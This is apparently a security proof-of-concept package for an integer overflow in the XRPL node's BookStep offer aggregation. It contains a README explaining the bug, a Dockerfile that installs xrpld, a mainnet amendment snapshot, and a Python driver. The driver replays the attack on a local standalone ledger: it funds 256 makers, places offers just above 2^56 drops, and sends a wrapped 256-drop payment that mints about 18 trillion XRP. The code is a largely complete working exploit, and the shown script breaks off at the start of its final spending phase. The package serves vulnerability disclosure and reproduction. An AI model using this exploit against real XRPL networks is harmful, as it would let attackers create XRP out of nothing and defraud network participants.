
BookStep XRP overflow

This folder reproduces the signed 64-bit XRP aggregation overflow in BookStep using the xrpld executable installed from XRPLF's official Ubuntu package repository. It is self-contained: the Docker image installs the node, and the included Python driver creates and exercises a new standalone ledger.
Bug summary

Attackers can inflate the XRP supply by trillions by triggering an integer overflow in offer processing. This catastrophic flaw bypasses inflation checks and severely compromises network integrity.
Description

The XRPL protocol processes multiple orders of the same quality together in BookStep. However, the helper function sum() in BookStep.cpp aggregates the XRPAmount inputs of these offers using std::accumulate. This invokes the unchecked operator+= in XRPAmount, which is backed by a signed 64-bit integer (int64_t).

template <class TCollection>
static auto
sum(TCollection const& col)
{
    using TResult = std::decay_t<decltype(*col.begin())>;
    if (col.empty())
        return TResult{beast::kZero};
    return std::accumulate(col.begin() + 1, col.end(), *col.begin());
};

When an attacker submits a transaction that consumes 256 carefully crafted offers, each requiring slightly more than 2^56 drops of XRP, the true aggregate sum exceeds the signed 64-bit maximum. The integer silently wraps around to a small positive value (e.g., 256 drops). The source account is charged only this wrapped amount, but each individual offer's unwrapped input is credited to its maker, creating trillions of XRP.

The global anti-inflation invariant fails to catch this catastrophic inflation because XRPNotCreated independently accumulates all ledger balance changes using the same unchecked 64-bit integer arithmetic. The invariant's accumulator experiences the exact same overflow behavior, resulting in a false negative that permits the transaction.

    switch (after->getType())
    {
        case ltACCOUNT_ROOT:
            drops_ += (*after)[sfBalance].xrp().drops();
            break;

Impact

An attacker can arbitrarily mint approximately 18.45 trillion XRP in a single successful transaction. This catastrophically violates the ledger's fixed supply constraints, completely destroys network integrity, and would cause a collapse of economic confidence and value in the XRP network.

The final PoC phase proves that the resulting balance is spendable by sending 70 billion XRP from one credited maker to the original payer in the next ledger. The follow-up payment must validate with tesSUCCESS, produce the exact sender and recipient balance changes, and burn only its normal fee.
Contents

rippled/tests/security/full_poc/

full_poc/
├── Dockerfile
├── README.md
├── mainnet-107158146.json
└── poc.py

    Dockerfile follows the official Ubuntu 24.04 installation procedure and installs xrpld from packages.xrplf.org.
    poc.py All paths, filenames, version checks, and RPC settings are hardcoded for the container; it accepts no command-line arguments.
    mainnet-107158146.json pins the amendments, fees, and reserves used by the replay.

Reproduction

From the repository root, build the image:

docker build --pull \
  --tag local/xrpld-bookstep-full-poc:ubuntu-24.04 \
  tests/security/full_poc

Create a new output directory:

mkdir build/full-poc-result

Run the container with networking disabled and the output directory mounted at /output:

docker run --rm \
  --network none \
  --user "$(id -u):$(id -g)" \
  --mount "type=bind,source=$(pwd)/build/full-poc-result,target=/output" \
  local/xrpld-bookstep-full-poc:ubuntu-24.04

A successful run exits with status zero and writes the full result to build/full-poc-result/proof/proof.json, the validated transaction to proof/validated-transaction.json, and preserves the generated standalone ledger configuration, database, and server logs under proof/.
Official package installation mirrored by the Dockerfile

The Dockerfile implements the public Install xrpld on Ubuntu or Debian steps:

    use Ubuntu 24.04;
    install HTTPS, CA certificate, wget, and GPG prerequisites;
    download XRPLF's signing key and verify fingerprint B655416741221F780FBCFBC9AA84D41A11D29FA9;
    add XRPLF's stable Debian repository; and
    run apt install xrpld.

The documentation installs the latest stable package. This PoC additionally requires the node to report version 3.4.0, so it fails safely if the stable repository advances to another release. On 2026-09-22 the repository supplied xrpld 3.4.0-1.

The documentation's systemctl status xrpld check is not applicable inside a Docker build without systemd. Instead, the build executes xrpld --version, and the replay starts that installed executable directly.
Dockerfile
FROM ubuntu:24.04

ARG DEBIAN_FRONTEND=noninteractive

# These steps mirror the official Ubuntu installation instructions. Docker
# build steps already run as root, so the documentation's sudo is omitted.
RUN apt -y update
RUN apt -y install apt-transport-https ca-certificates wget gnupg
RUN apt -y install python3 python3-requests
RUN install -m 0755 -d /etc/apt/keyrings && \
    wget -qO /etc/apt/keyrings/xrplf.asc https://packages.xrplf.org/xrplf.asc
RUN test "$(gpg --show-keys --with-colons /etc/apt/keyrings/xrplf.asc \
        | awk -F: '$1 == "fpr" { print $10; exit }')" \
    = "B655416741221F780FBCFBC9AA84D41A11D29FA9"
RUN echo "deb [signed-by=/etc/apt/keyrings/xrplf.asc] https://packages.xrplf.org/repository/deb-stable any main" \
    | tee /etc/apt/sources.list.d/xrplf.list
RUN apt -y update
RUN apt -y install xrpld

RUN /usr/bin/xrpld --version

WORKDIR /opt/full-poc
COPY poc.py mainnet-107158146.json ./

ENTRYPOINT ["python3", "/opt/full-poc/poc.py"]
mainnet-107158146.json
{
  "account_reserve_drops": 1000000,
  "amendment_ids": [
    "42426C4D4F1009EE67080A9B7965B44656D7714D104A72F9B4369F97ABF044EE",
    "4C97EBA926031A7CF7D7B36FDE3ED66DDA5421192D63DE53FFB46E43B9DC8373",
    "6781F8368C4771B83E8B821D88F580202BCB4228075297B19E4FDC5233F1EFDC",
    "740352F2412A9909880C23A559FCECEDA3BE2126FED62FC7660D628A06927F11",
    "1562511F573A19AE9BD103B5D6B9E01B3B46805AEC5D3C4805C902B514399146",
    "532651B4FD58DF8922A49BA101AB3E996E5BFBF95A913B3E392504863E63B164",
    "08DE7D96082187F6E6578530258C77FAABABE4C20474BDB82F04B021F1A68647",
    "E2E6F2866106419B88C50045ACE96368558C345566AC8F2BDF5A5B5587F0E6FA",
    "07D43DCE529B15A10827E5E04943B496762F9A88E3268269D69C44BE49E21104",
    "42EEA5E28A97824821D4EF97081FE36A54E9593C6E4F20CBAE098C69D2E072DC",
    "DC9CA96AEA1DCF83E527D1AFC916EFAF5D27388ECA4060A88817C1238CAEE0BF",
    "1D3463A5891F9E589C5AE839FFAC4A917CE96197098A1EF22304E1BC5B98A454",
    "6C92211186613F9647A89DFFBAB8F94C99D4C7E956D495270789128569177DA1",
    "CC5ABAE4F3EC92E94A59B1908C2BE82D2228B6485C00AFF8F22DF930D89C194E",
    "B9E739B8296B4A1BB29BE990B17D66E21B62A300A909F25AC55C22D6C72E1F9D",
    "B4D44CC3111ADD964E846FC57760C8B50FFCD5A82C86A72756F6B058DDDF96AD",
    "67A34F2CF55BFC0F93AACD5B281413176FEE195269FA6D95219A2DF738671172",
    "F64E1EABBE79D55B3BB82020516CEC2C582A98A6BFE20FBE9BB6A0D233418064",
    "7117E2EC2DBF119CA55181D69819F1999ECEE1A0225A7FD2B9ED47940968479C",
    "58BE9B5968C4DA7C59BA900961828B113E5490699B21877DEF9A31E9D0FE5D5F",
    "CA7C02118BA27599528543DFE77BA6838D1B0F43B447D4D7F53523CE6A0E9AC2",
    "5D08145F0A4983F23AFFFF514E83FAD355C5ABFBB6CAB76FB5BC8519FF5F33BE",
    "3CBC5C4E630A1B82380295CDA84B32B49DD066602E74E39B85EF64137FA65194",
    "FBD513F1B893AC765B78F250E6FFA6A11B573209D1842ADC787C850696741288",
    "2CD5286D8D687E98B41102BDD797198E81EA41DF7BD104E6561FEB104EFF2561",
    "586480873651E106F1D6339B0C4A8945BA705A777F3F4524626FF1FC07EFE41D",
    "C4483A1896170C66C098DEA5B0E024309C60DC960DE5F01CD7AF986AA3D9AD37",
    "8F81B066ED20DAECA20DF57187767685EEF3980B228E0667A650BAF24426D3B4",
    "621A0B264970359869E3C0363A899909AAB7A887C8B73519E4ECF952D33258A8",
    "30CD365592B8EE40489BA01AE2F7555CAC9C983145871DC82A42A31CF5BAE7D9",
    "157D2D480E006395B76F948E3E07A45A05FE10230D88A7993C71F97AE4B1F2D1",
    "00C1FC4A53E60AB02C864641002B3172F38677E29C26C5406685179B37E1EDAC",
    "89308AF3B8B10B7192C4E613E1D2E4D9BA64B2EE2D5232402AE82A6A7220D953",
    "3012E8230864E95A58C60FD61430D7E1B4D3353195F2981DC12B0C7C0950FFAC",
    "1F4AFA8FA1BC8827AD4C0F682C03A8B671DCDF6B5C4DE36D44243A684103EF88",
    "4F46DF03559967AC60F2EB272FEFE3928A7594A45FF774B87A7E540DB0F8F068",
    "25BA44241B3BD880770BFA4DA21C7180576831855368CBEC6A3154FDE4A7676E",
    "452F5906C46D46F407883344BFDD90E672B672C5E9943DB4891E3A34FEEEB9DB",
    "AF8DF7465C338AE64B1E937D6C8DA138C0D63AD5134A68792BBBE1F63356C422",
    "B6B3EEDC0267AB50491FDC450A398AF30DBCD977CECED8BEF2499CAB5DAC19E2",
    "955DF3FA5891195A9DAEFA1DDC6BB244B545DDE1BAA84CBB25D5F12A8DA68A0C",
    "B4E4F5D2D6FB84DF7399960A732309C9FD530EAE5941838160042833625A6076",
    "B2A4DB846F0891BF2C76AB2F2ACC8F5B4EC64437135C6E56F3F859DE5FFD5856",
    "DF8B4536989BDACE3F934F29423848B9F1D76D09BE6A1FCFE7E7F06AA26ABEAD",
    "32A122F1352A4C7B3A6D790362CC34749C5E57FCE896377BFDC6CCD14F6CD627",
    "98DECF327BF79997AEC178323AD51A830E457BFC6D454DAF3E46E5EC42DC619F",
    "73761231F7F3D94EC3D8C63D91BDD0D89045C6F71B917D1925C01253515A6669",
    "F1ED6B4A411D8B872E65B9DCB4C8B100375B0DD3D62D07192E011D6D7F339013",
    "75A7E01C505DD5A179DFE3E000A9B6F1EDDEB55A12F95579A23E15B15DC8BE5A",
    "47C3002ABA31628447E8E9A8B315FAA935CE30183F9A9B86845E469CA2CDC3DF",
    "2E2FB9CF8A44EB80F4694D38AADAE9B8B7ADAFD2F092E10068E61C98C4F092B0",
    "27CD95EE8E1E5A537FF2F89B6CEB7C622E78E9374EBD7DCBEDFAE21CD6F16E0A",
    "AE35ABDEFBDE520372B31C957020B34A7A4A9DC3115A69803A44016477C84D6E",
    "56B241D7A43D40354D02A9DC4C8DF5C7A1F930D92A9035C4E12291B3CA3E1C2B",
    "8CC0774A3BF66D1D22E76BBDA8E8A232E6B6313834301B3B23E8601196AE6455",
    "93E516234E35E08CA689FA33A6D38E103881F8DCB53023F728C307AA89D515A7",
    "C393B3AEEBF575E475F0C60D5E4241B2070CC4D0EB6C4846B1A07508FAEFC485",
    "12523DF04B553A0B1AD74F42DDB741DE8DC06A03FC089A0EF197E2A87F1D8107",
    "3318EA0CF0755AF15DAC19F2B5C5BCBFF4B78BDD57609ACCAABE2C41309B051A",
    "15D61F0C6DB6A2F86BCF96F1E2444FEC54E705923339EC175BD3E517C8B3FF91",
    "03BDC0099C4E14163ADA272C1B6F6FABB448CC3E51F522F978041E4B57D9158C",
    "35291ADD2D79EB6991343BDA0912269C817D0F094B02226C1C14AD2858962ED4",
    "755C971C29971C9F20C6F080F2ED96F87884E40AD19554A5EBECDCEC8A1F77FE",
    "7BB62DC13EC72B775091E9C71BF8CF97E122647693B50C5E87A80DFD6FCFAC50",
    "DB432C3A09D9D5DFC7859F39AE5FF767ABC59AED0A9FB441E83B814D8946C109",
    "96FD2F293A519AE1DB6F8BED23E4AD9119342DA7CB6BAFD00953D16C54205D8B",
    "726F944886BCDF7433203787E93DD9AA87FAB74DFE3AF4785BA03BEFC97ADA1F",
    "C7981B764EC4439123A86CC7CCBA436E9B3FF73B3F10A0AE51882E404522FC41",
    "9196110C23EA879B4229E51C286180C7D02166DA712559F634372F5264D0EC59",
    "763C37B352BE8C7A04E810F8E462644C45AFEAD624BF3894A08E5C917CF9FF39",
    "31E0DA76FB8FB527CADCDF0E61CB9C94120966328EFA9DCA202135BAF319C0BA",
    "1E7ED950F2F13C4F8E2A54103B74D57D5D298FFDBD005936164EE9E6484C438C",
    "EE3CF852F0506782D05E65D49E5DCC3D16D50898CD1B646BAE274863401CC3CE",
    "DAF3A6EB04FA5DC51E8E4F23E9B7022B693EFA636F23F22664746C77B5786B23",
    "83FD6594FF83C1D105BD2B41D7E242D86ECB4A8220BD9AF4DA35CB0F69E39B2A",
    "8EC4304A06AF03BE953EA6EDA494864F6F3F30AA002BABA35869FBB8C6AE5D52",
    "C1CE18F2A268E6A849C27B3DE485006771B4C01B2FCEC4F18356FE92ECD6BB74",
    "D3456A862DC07E382827981CA02E21946E641877F19B8889031CC57FDCAC83E2",
    "B32752F7DCC41FB86534118FC4EEC8F56E7BD0A7DB60FD73F93F257233C08E3A",
    "7CA70A7674A26FA517412858659EBC7EDEEF7D2D608824464E6FDEFD06854E14",
    "1CB67D082CF7D9102412D34258CEDB400E659352D3B207348889297A6D90F5EF",
    "950AE2EA4654E47F04AA8739C0B214E242097E802FD372D24047A89AB1F5EC38",
    "41765F664A8D67FF03DDB1C1A893DE6273690BA340A6C2B07C8D29D0DD013D3A",
    "AB8D932A5F338903FE5BCBD80B611FFED70839ABA3170E9CE01D947C0EDEDCF2",
    "FF2D1E13CF6D22427111B967BD504917F63A900CECD320D6FD3AC9FA90344631",
    "6143A27B71F7DAF9330ECA7C5EC3D54C8083A4FDEF7016737EEC06AB61E82EE0",
    "5E9586DB3D765B4C5794658FB6BB385071E9838DF4016027E6E26820C8526724",
    "32B8614321F7E070419115ABEAB1742EA20F3E3AF34432B5E2F474F8083260DC",
    "A730EB18A9D4BB52502C898589558B4CCEB4BE10044500EE5581137A2E80E849",
    "138B968F25822EFBF54C00F97031221C47B1EAB8321D93C7C2AEAF85F04EC5DF",
    "677E401A423E3708363A36BA8B3A7D019D21AC5ABD00387BDBEA6BDE4C91247E",
    "303ACB16CF8DBD3B5C34F131A9D19A7DE01AE05F480A8A682B869D1B4AAC8CFC",
    "21B8D2F76F68E11E9C077A43BBBC394136E9987E99DDB73966DD68419467E431",
    "3298D47E1F3A8A24FECAA30F699B8FE1DD234E072834BA099AD8180FFCE0FEC4"
  ],
  "base_fee_drops": 10,
  "feature_names": [
    "FeeEscalation",
    "MultiSign",
    "TrustSetAuth",
    "Flow",
    "CryptoConditions",
    "TickSize",
    "PayChan",
    "fix1368",
    "Escrow",
    "fix1373",
    "EnforceInvariants",
    "fix1528",
    "fix1512",
    "SortedDirectories",
    "fix1523",
    "fix1201",
    "fix1513",
    "DepositAuth",
    "fix1571",
    "fix1623",
    "fix1543",
    "fix1515",
    "DepositPreauth",
    "fix1578",
    "fixTakerDryOfferRemoval",
    "MultiSignReserve",
    "fixMasterKeyAsRegularKey",
    "fixCheckThreading",
    "fixPayChanRecipientOwnerDir",
    "DeletableAccounts",
    "Checks",
    "RequireFullyCanonicalSig",
    "fixQualityUpperBound",
    "FlowCross",
    "HardenedValidations",
    "fixAmendmentMajorityCalc",
    "fix1781",
    "fixSTAmountCanonicalize",
    "FlowSortStrands",
    "fixRmSmallIncreasedQOffers",
    "TicketBatch",
    "NegativeUNL",
    "ExpandedSignerList",
    "fixRemoveNFTokenAutoTrustLine",
    "NonFungibleTokensV1_1",
    "CheckCashMakesTrustLine",
    "fixNonFungibleTokensV1_2",
    "fixTrustLinesToSelf",
    "ImmediateOfferKilled",
    "DisallowIncoming",
    "fixUniversalNumber",
    "fixReducedOffersV1",
    "fixNFTokenRemint",
    "Clawback",
    "AMM",
    "XRPFees",
    "fixInnerObjTemplate",
    "fixAMMOverflowOffer",
    "fixFillOrKill",
    "fixDisallowIncomingV1",
    "fixNFTokenReserve",
    "fixAMMv1_1",
    "fixEmptyDID",
    "fixPreviousTxnID",
    "DID",
    "PriceOracle",
    "AMMClawback",
    "fixNFTokenPageLinks",
    "fixInnerObjTemplate2",
    "fixEnforceNFTokenTrustline",
    "fixReducedOffersV2",
    "fixAMMv1_2",
    "NFTokenMintOffer",
    "DeepFreeze",
    "fixFrozenLPTokenTransfer",
    "fixInvalidTxFlags",
    "DynamicNFT",
    "fixPayChanCancelAfter",
    "fixEnforceNFTokenTrustlineV2",
    "fixAMMv1_3",
    "Credentials",
    "MPTokensV1",
    "fixDirectoryLimit",
    "fixMPTDeliveredAmount",
    "fixPriceOracleOrder",
    "fixIncludeKeyletFields",
    "fixAMMClawbackRounding",
    "fixTokenEscrowV1",
    "PermissionedDomains",
    "TokenEscrow",
    "PermissionedDEX",
    "fixCleanup3_1_3",
    "fixCleanup3_2_0",
    "fixCleanup3_3_0"
  ],
  "ledger_hash": "49FCF41778EF192C310304836A330F02D493EC05F0452DC7BBA7E83BF7E2AC7E",
  "ledger_index": 107158146,
  "owner_reserve_drops": 200000,
  "source": "https://s1.ripple.com:51234/"
}
poc.py
#!/usr/bin/env python3

from __future__ import annotations

import hashlib
import json
import os
from pathlib import Path
import signal
import subprocess
import sys
import time
from decimal import Decimal
from typing import Any

import requests


# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

MASTER_ACCOUNT = "rHb9CJAWyB4rj91VRWn96DkukG4bwdtyTh"
MASTER_SEED = "snoPBrXtMeMyMHUVTgbuqAfg1SUTb"

MAKER_COUNT = 256
OFFER_DROPS = (1 << 56) + 1
SEND_MAX_DROPS = 256
FEE_DROPS = 10
# Mainnet snapshot reserve: 1 XRP base + 0.2 XRP per owned object. Makers
# briefly own a trust line and an offer, so 5 XRP is comfortably sufficient.
FUNDING_DROPS = 5_000_000
SPENDABILITY_DROPS = 70_000_000_000_000_000  # 70 billion XRP
MAX_ACCOUNT_DROPS = 100_000_000_000_000_000

FEE_SETTINGS_INDEX = "4BC50C9B0D8515D3EAAE1E74B29A95804346C491EE1A95BF25E4AAB854A6A651"
ENFORCE_INVARIANTS_ID = "DC9CA96AEA1DCF83E527D1AFC916EFAF5D27388ECA4060A88817C1238CAEE0BF"

XRPLD_PATH = Path("/usr/bin/xrpld")
SNAPSHOT_PATH = Path("/opt/full-poc/mainnet-107158146.json")
WORK_DIR = Path("/output/proof")
CONFIG_PATH = WORK_DIR / "xrpld.cfg"
PROOF_PATH = WORK_DIR / "proof.json"
VALIDATED_TX_PATH = WORK_DIR / "validated-transaction.json"
SPENDABILITY_TX_PATH = WORK_DIR / "spendability-transaction.json"
MAINNET_CONFIG_PATH = WORK_DIR / "mainnet-config.json"
SERVER_LOG_PATH = WORK_DIR / "server.stdout.log"
DEBUG_LOG_PATH = WORK_DIR / "debug.log"
DATABASE_PATH = WORK_DIR / "database"
NUDB_PATH = WORK_DIR / "nudb"

REQUIRED_VERSION = "3.4.0"
RPC_HOST = "127.0.0.1"
RPC_PORT = 5005
RPC_URL = f"http://{RPC_HOST}:{RPC_PORT}/"


class PocError(RuntimeError):
    """Raised when the local replay does not behave exactly as expected."""


class Rpc:
    """Small JSON-RPC client for the localhost-only standalone node."""

    def __init__(self):
        self.url = RPC_URL
        self.request_id = 0
        self.session = requests.Session()
        self.session.trust_env = False

    def call(self, method: str, params: dict[str, Any] | None = None) -> dict[str, Any]:
        self.request_id += 1
        payload = {
            "jsonrpc": "1.0",
            "id": self.request_id,
            "method": method,
            "params": [params or {}],
        }

        try:
            response = self.session.post(self.url, json=payload, timeout=60)
            response.raise_for_status()
            envelope = response.json()
        except (
            requests.RequestException,
            requests.exceptions.JSONDecodeError,
        ) as error:
            raise PocError(f"RPC {method} failed: {error}") from error

        result = envelope.get("result")
        if not isinstance(result, dict):
            raise PocError(f"RPC {method} returned malformed JSON: {envelope}")
        if result.get("status") == "error" or result.get("error"):
            raise PocError(f"RPC {method} returned an error: {result}")
        return result


# ---------------------------------------------------------------------------
# Minimal plumbing. The actual replay starts in run_challenge() below.
# ---------------------------------------------------------------------------


def amendment_id(name: str) -> str:
    return hashlib.sha512(name.encode()).hexdigest()[:64].upper()


def load_snapshot(path: Path) -> dict[str, Any]:
    try:
        snapshot = json.loads(path.read_text(encoding="utf-8"))
    except (OSError, json.JSONDecodeError) as error:
        raise PocError(f"could not load Mainnet snapshot {path}: {error}") from error

    required = {
        "account_reserve_drops",
        "amendment_ids",
        "base_fee_drops",
        "feature_names",
        "ledger_hash",
        "ledger_index",
        "owner_reserve_drops",
    }
    missing = sorted(required - snapshot.keys())
    if missing:
        raise PocError(f"Mainnet snapshot is missing: {', '.join(missing)}")

    names = snapshot["feature_names"]
    ids = snapshot["amendment_ids"]
    if not isinstance(names, list) or not all(isinstance(item, str) for item in names):
        raise PocError("feature_names must be a list of strings")
    if not isinstance(ids, list) or not all(isinstance(item, str) for item in ids):
        raise PocError("amendment_ids must be a list of strings")
    if len(names) != len(ids) or {amendment_id(name) for name in names} != set(ids):
        raise PocError("snapshot feature names do not match its amendment IDs")
    if ENFORCE_INVARIANTS_ID not in ids:
        raise PocError("snapshot does not enable EnforceInvariants")

    for field in (
        "ledger_index",
        "base_fee_drops",
        "account_reserve_drops",
        "owner_reserve_drops",
    ):
        if not isinstance(snapshot[field], int) or snapshot[field] <= 0:
            raise PocError(f"snapshot has an invalid {field}")
    if not isinstance(snapshot["ledger_hash"], str) or len(snapshot["ledger_hash"]) != 64:
        raise PocError("snapshot has an invalid ledger hash")
    return snapshot


def write_config(snapshot: dict[str, Any]) -> None:
    DATABASE_PATH.mkdir()
    features = "\n".join(snapshot["feature_names"])
    CONFIG_PATH.write_text(
        f"""[server]
port_rpc_admin_local
[port_rpc_admin_local]
ip = {RPC_HOST}
port = {RPC_PORT}
protocol = http
admin = {RPC_HOST}
[node_size]
tiny
[voting]
reference_fee = {snapshot['base_fee_drops']}
account_reserve = {snapshot['account_reserve_drops']}
owner_reserve = {snapshot['owner_reserve_drops']}
[features]
{features}
[node_db]
type = NuDB
path = {NUDB_PATH}
[database_path]
{DATABASE_PATH}
[debug_logfile]
{DEBUG_LOG_PATH}
[signing_support]
true
[ledger_history]
64
[ssl_verify]
0
""",
        encoding="utf-8",
    )


def wait_until_ready(rpc: Rpc, process: subprocess.Popen[bytes]) -> dict[str, Any]:
    deadline = time.monotonic() + 60
    last_error: Exception | None = None
    while time.monotonic() < deadline:
        if process.poll() is not None:
            raise PocError(f"xrpld exited during startup with status {process.returncode}")
        try:
            return rpc.call("server_info")
        except PocError as error:
            last_error = error
            time.sleep(0.2)
    raise PocError(f"xrpld did not become ready: {last_error}")


def wallet(rpc: Rpc, label: str) -> dict[str, str]:
    result = rpc.call(
        "wallet_propose",
        {
            "passphrase": f"bookstep-overflow-localnet-{label}",
            "key_type": "secp256k1",
        },
    )
    return {"account": result["account_id"], "seed": result["master_seed"]}


def account_data(rpc: Rpc, account: str) -> dict[str, Any]:
    return rpc.call(
        "account_info", {"account": account, "ledger_index": "current"}
    )["account_data"]


def sequence(rpc: Rpc, account: str) -> int:
    return int(account_data(rpc, account)["Sequence"])


def balance(rpc: Rpc, account: str) -> int:
    return int(account_data(rpc, account)["Balance"])


def submit(rpc: Rpc, seed: str, tx: dict[str, Any]) -> dict[str, Any]:
    tx = dict(tx)
    tx.setdefault("Fee", str(FEE_DROPS))
    result = rpc.call("submit", {"secret": seed, "tx_json": tx})
    if result.get("engine_result") != "tesSUCCESS":
        raise PocError(
            f"transaction failed: {result.get('engine_result')} "
            f"({result.get('engine_result_message', 'no message')})"
        )
    return result


def close_ledger(rpc: Rpc, label: str) -> None:
    result = rpc.call("ledger_accept")
    print(f"    closed ledger {result.get('ledger_current_index', '?')} after {label}")


def total_coins(rpc: Rpc) -> int:
    result = rpc.call("ledger", {"ledger_index": "closed", "transactions": False})
    return int(result["ledger"]["total_coins"])


def wait_for_tx(rpc: Rpc, tx_hash: str) -> dict[str, Any]:
    deadline = time.monotonic() + 60
    last_error: Exception | None = None
    while time.monotonic() < deadline:
        try:
            result = rpc.call("tx", {"transaction": tx_hash, "binary": False})
            if result.get("validated") is True:
                return result
        except PocError as error:
            last_error = error
        time.sleep(0.25)
    raise PocError(f"transaction {tx_hash} did not validate: {last_error}")


def fee_settings(rpc: Rpc) -> dict[str, int]:
    node = rpc.call(
        "ledger_entry",
        {"ledger_index": "current", "index": FEE_SETTINGS_INDEX},
    )["node"]
    base_fee = (
        int(node["BaseFeeDrops"])
        if "BaseFeeDrops" in node
        else int(node["BaseFee"], 16)
    )
    return {
        "base_fee_drops": base_fee,
        "account_reserve_drops": int(
            node.get("ReserveBaseDrops", node.get("ReserveBase"))
        ),
        "owner_reserve_drops": int(
            node.get("ReserveIncrementDrops", node.get("ReserveIncrement"))
        ),
    }


def metadata(tx: dict[str, Any]) -> dict[str, Any]:
    value = tx.get("meta") or tx.get("meta_json")
    if not isinstance(value, dict):
        raise PocError("validated transaction has no JSON metadata")
    return value


def metadata_result(meta: dict[str, Any]) -> str | None:
    return meta.get("TransactionResult") or meta.get("transaction_result")


def deleted_offers(meta: dict[str, Any]) -> int:
    count = 0
    for wrapper in meta.get("AffectedNodes", meta.get("affected_nodes", [])):
        node = wrapper.get("DeletedNode") or wrapper.get("deleted_node")
        if node and node.get("LedgerEntryType", node.get("ledger_entry_type")) == "Offer":
            count += 1
    return count


def iou_balance(rpc: Rpc, account: str, issuer: str) -> Decimal:
    result = rpc.call(
        "account_lines",
        {"account": account, "peer": issuer, "ledger_index": "current"},
    )
    lines = [line for line in result.get("lines", []) if line.get("currency") == "USD"]
    if len(lines) != 1:
        raise PocError(f"expected one USD trust line, got {lines}")
    return Decimal(lines[0]["balance"])


# ---------------------------------------------------------------------------
# The challenge: setup and trigger, in execution order.
# ---------------------------------------------------------------------------


def run_challenge(
    rpc: Rpc,
    server_info: dict[str, Any],
    snapshot: dict[str, Any],
) -> dict[str, Any]:
    print("[1/9] Check that the standalone ledger matches the pinned Mainnet settings")
    local_fees = fee_settings(rpc)
    expected_fees = {
        key: snapshot[key]
        for key in (
            "base_fee_drops",
            "account_reserve_drops",
            "owner_reserve_drops",
        )
    }
    if local_fees != expected_fees:
        raise PocError(f"local fees/reserves differ: {local_fees} != {expected_fees}")
    print(
        f"    ledger {snapshot['ledger_index']}, "
        f"{len(snapshot['amendment_ids'])} amendments, fees/reserves match"
    )

    print("[2/9] Generate the issuer, payer, destination, and 256 makers")
    issuer = wallet(rpc, "issuer")
    source = wallet(rpc, "source")
    destination = wallet(rpc, "destination")
    makers = [wallet(rpc, f"maker-{index:03d}") for index in range(MAKER_COUNT)]

    print("[3/9] Fund all local accounts")
    master_sequence = sequence(rpc, MASTER_ACCOUNT)
    accounts = [issuer, source, destination, *makers]
    for index, account in enumerate(accounts, 1):
        submit(
            rpc,
            MASTER_SEED,
            {
                "TransactionType": "Payment",
                "Account": MASTER_ACCOUNT,
                "Destination": account["account"],
                "Amount": str(FUNDING_DROPS),
                "Sequence": master_sequence,
            },
        )
        master_sequence += 1
        if index % 32 == 0 or index == len(accounts):
            print(f"    funded {index}/{len(accounts)}")
    close_ledger(rpc, "funding")

    print("[4/9] Create trust lines and issue one USD to each maker")
    issuer_sequence = sequence(rpc, issuer["account"])
    submit(
        rpc,
        issuer["seed"],
        {
            "TransactionType": "AccountSet",
            "Account": issuer["account"],
            "SetFlag": 8,
            "Sequence": issuer_sequence,
        },
    )
    issuer_sequence += 1

    maker_sequences: dict[str, int] = {}
    for index, maker in enumerate(makers, 1):
        maker_sequence = sequence(rpc, maker["account"])
        submit(
            rpc,
            maker["seed"],
            {
                "TransactionType": "TrustSet",
                "Account": maker["account"],
                "LimitAmount": {
                    "currency": "USD",
                    "issuer": issuer["account"],
                    "value": "2",
                },
                "Sequence": maker_sequence,
            },
        )
        maker_sequences[maker["account"]] = maker_sequence + 1

        submit(
            rpc,
            issuer["seed"],
            {
                "TransactionType": "Payment",
                "Account": issuer["account"],
                "Destination": maker["account"],
                "Amount": {
                    "currency": "USD",
                    "issuer": issuer["account"],
                    "value": "1",
                },
                "Sequence": issuer_sequence,
            },
        )
        issuer_sequence += 1
        if index % 32 == 0:
            print(f"    provisioned {index}/{MAKER_COUNT}")

    submit(
        rpc,
        destination["seed"],
        {
            "TransactionType": "TrustSet",
            "Account": destination["account"],
            "LimitAmount": {
                "currency": "USD",
                "issuer": issuer["account"],
                "value": "1000",
            },
            "Sequence": sequence(rpc, destination["account"]),
        },
    )
    close_ledger(rpc, "trust-line setup")

    print(f"[5/9] Place 256 offers at {OFFER_DROPS} drops for one USD each")
    for index, maker in enumerate(makers, 1):
        submit(
            rpc,
            maker["seed"],
            {
                "TransactionType": "OfferCreate",
                "Account": maker["account"],
                "TakerPays": str(OFFER_DROPS),
                "TakerGets": {
                    "currency": "USD",
                    "issuer": issuer["account"],
                    "value": "1",
                },
                "Sequence": maker_sequences[maker["account"]],
            },
        )
        if index % 32 == 0:
            print(f"    placed {index}/{MAKER_COUNT}")
    close_ledger(rpc, "offer creation")

    print("[6/9] Record balances immediately before the trigger")
    makers_before = {
        maker["account"]: balance(rpc, maker["account"]) for maker in makers
    }
    source_before = balance(rpc, source["account"])
    coins_before = total_coins(rpc)

    print("[7/9] Send 256 USD with a wrapped SendMax of only 256 drops")
    trigger = {
        "TransactionType": "Payment",
        "Account": source["account"],
        "Destination": destination["account"],
        "Amount": {
            "currency": "USD",
            "issuer": issuer["account"],
            "value": str(MAKER_COUNT),
        },
        "SendMax": str(SEND_MAX_DROPS),
        "Paths": [[{"currency": "USD", "issuer": issuer["account"]}]],
        "Sequence": sequence(rpc, source["account"]),
        "Fee": str(FEE_DROPS),
    }
    rpc.call("log_level", {"severity": "trace"})
    submitted = submit(rpc, source["seed"], trigger)
    tx_hash = submitted.get("tx_json", {}).get("hash") or submitted.get("tx_hash")
    if not tx_hash:
        raise PocError("submit response did not contain a transaction hash")
    close_ledger(rpc, "trigger transaction")

    validated = wait_for_tx(rpc, str(tx_hash))
    VALIDATED_TX_PATH.write_text(
        json.dumps(validated, indent=2, sort_keys=True) + "\n",
        encoding="utf-8",
    )

    print("[8/9] Verify the wrapped debit and the unwrapped maker credits")
    meta = metadata(validated)
    makers_after = {
        maker["account"]: balance(rpc, maker["account"]) for maker in makers
    }
    source_after = balance(rpc, source["account"])
    coins_after = total_coins(rpc)

    maker_deltas = {
        account: makers_after[account] - before
        for account, before in makers_before.items()
    }
    maker_total = sum(maker_deltas.values())
    source_delta = source_after - source_before
    affected_delta = maker_total + source_delta
    destination_usd = iou_balance(rpc, destination["account"], issuer["account"])
    offer_deletions = deleted_offers(meta)

    print("[9/9] Spend 70 billion of the credited XRP in a new ledger")
    spend_sender = makers[0]
    spend_recipient = source
    spend_sender_before = balance(rpc, spend_sender["account"])
    spend_recipient_before = balance(rpc, spend_recipient["account"])
    spend_coins_before = total_coins(rpc)
